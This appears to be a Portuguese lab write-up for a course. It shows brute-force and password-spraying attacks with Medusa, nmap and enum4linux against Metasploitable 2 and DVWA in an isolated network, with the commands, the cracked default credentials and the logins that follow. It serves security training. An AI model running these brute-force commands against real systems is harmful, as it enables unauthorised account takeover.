# Laboratório prático DIO
Projeto prático de cibersegurança em laboratório isolado para simular ataques de força bruta e password spraying com Kali Linux e Medusa contra alvos vulneráveis (como Metasploitable 2 e DVWA), registrando evidências e medidas de defesa.

Todos os testes descritos foram executados exclusivamente em laboratório local isolado (`Host-Only`) e controlado, com fins educacionais. Não reproduza estas técnicas em sistemas ou redes sem autorização expressa.

# Configuração do Ambiente
1. Instalar e configurar duas máquinas virtuais, uma com Kali Linux para poder realizar os testes e a outra com Metaxploit 2 para servir de laboratório, sendo as duas máquinas em rede Host-Only para evitar exposição a redes externas. Por segurança, salvar uma snapshots das máquinas antes da execução para restaurar o laboratório limpo. Salvar um snapshot das duas máquinas para ter um ponto de reversão. Ao fim checar a conexão realizando um ping para o ip do Metasploitable.

    ```bash
    ping -c 3 192.168.56.101
    ```

2. Mapear as portas que estão abertas no Metaxploit:

    ```bash
    nmap -sV -p 21,22,80,445,139 192.168.56.101
    ```

# Força bruta em FTP
1. Utilizar o medusa em conjunto com users.txt e pass.txt para tentar fazer um ataque de força bruta:
 
    ```bash
    medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
    ```

2. Resultado:

    ```bash
    2026-12-19 05:30:20 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
    ```

3. Com a credencial em mãos utilizar as credenciais do usuário msfadmin e senha msfadmin para acessar o FTP:

    ```bash
    ftp 192.168.56.101
    
    Name (192.168.56.101:kali): msfadmin
    331 Please specify the password.
    Password: msfadmin
    230 Login successful.
    ```
# Formulário Web (DVWA)
1. Agora, utilizando o endereço http://192.168.56.101/dvwa/login.php como próximo laboratório e analisando as requisições e os campos de login:

    ```bash
    medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
    -m PAGE: '/dvwa/login.php' \
    -m FORM: 'username=^USER^password=^PASS^&Login=login' \
    -m 'FAIL=Login failed' -t 6
    ```


2. Resultado de destaque:

    ```bash
    2026-12-19 06:00:25 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 5 complete) Password: password (2 of 4 complete)
    2026-12-19 06:00:25 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
    ```

3. Agora com a informação das contas existentes o acesso da página é liberado.

# SMB
1. Fazendo a numeração com o seguinte comando:

    ```bash
    enum4linux -a 192.168.56.101 | tee enum4_output.txt     
    ```

2. Resultado de destaque:

    ```bash
    user:[games] rid:[0x3f2]
    user:[nobody] rid:[0x1f5]
    user:[bind] rid:[0x4ba]
    user:[proxy] rid:[0x402]
    user:[syslog] rid:[0x4b4]
    user:[user] rid:[0xbba]
    user:[www-data] rid:[0x42a]
    user:[root] rid:[0x3e8]
    user:[news] rid:[0x3fa]
    user:[postgres] rid:[0x4c0]
    user:[bin] rid:[0x3ec]
    user:[mail] rid:[0x3f8]
    user:[distccd] rid:[0x4c6]
    user:[proftpd] rid:[0x4ca]
    user:[dhcp] rid:[0x4b2]
    user:[daemon] rid:[0x3ea]
    user:[sshd] rid:[0x4b8]
    user:[man] rid:[0x3f4]
    user:[lp] rid:[0x3f6]
    user:[mysql] rid:[0x4c2]
    user:[gnats] rid:[0x43a]
    user:[libuuid] rid:[0x4b0]
    user:[backup] rid:[0x42c]
    user:[msfadmin] rid:[0xbb8]
    user:[telnetd] rid:[0x4c8]
    user:[sys] rid:[0x3ee]
    user:[klog] rid:[0x4b6]
    user:[postfix] rid:[0x4bc]
    ```

    ```bash
    medusa -h 192.168.56.101 -U usersSMB.txt -P passSMB.txt -M smbnt -t smbnt -t 2 -T 50
    ```

3. Resultado de destaque:

    2026-12-19 06:06:40 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 5, 1 complete) Password: msfadmin (4 of 5 complete)
    2026-12-19 06:06:40 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]

4. Agora confirmando o acesso da invasão:

    ```bash
    smbclient -L //192.168.56.101 -U msfadmin                               
    Password for [WORKGROUP\msfadmin]: msfadmin

            Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
    Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE
        ```
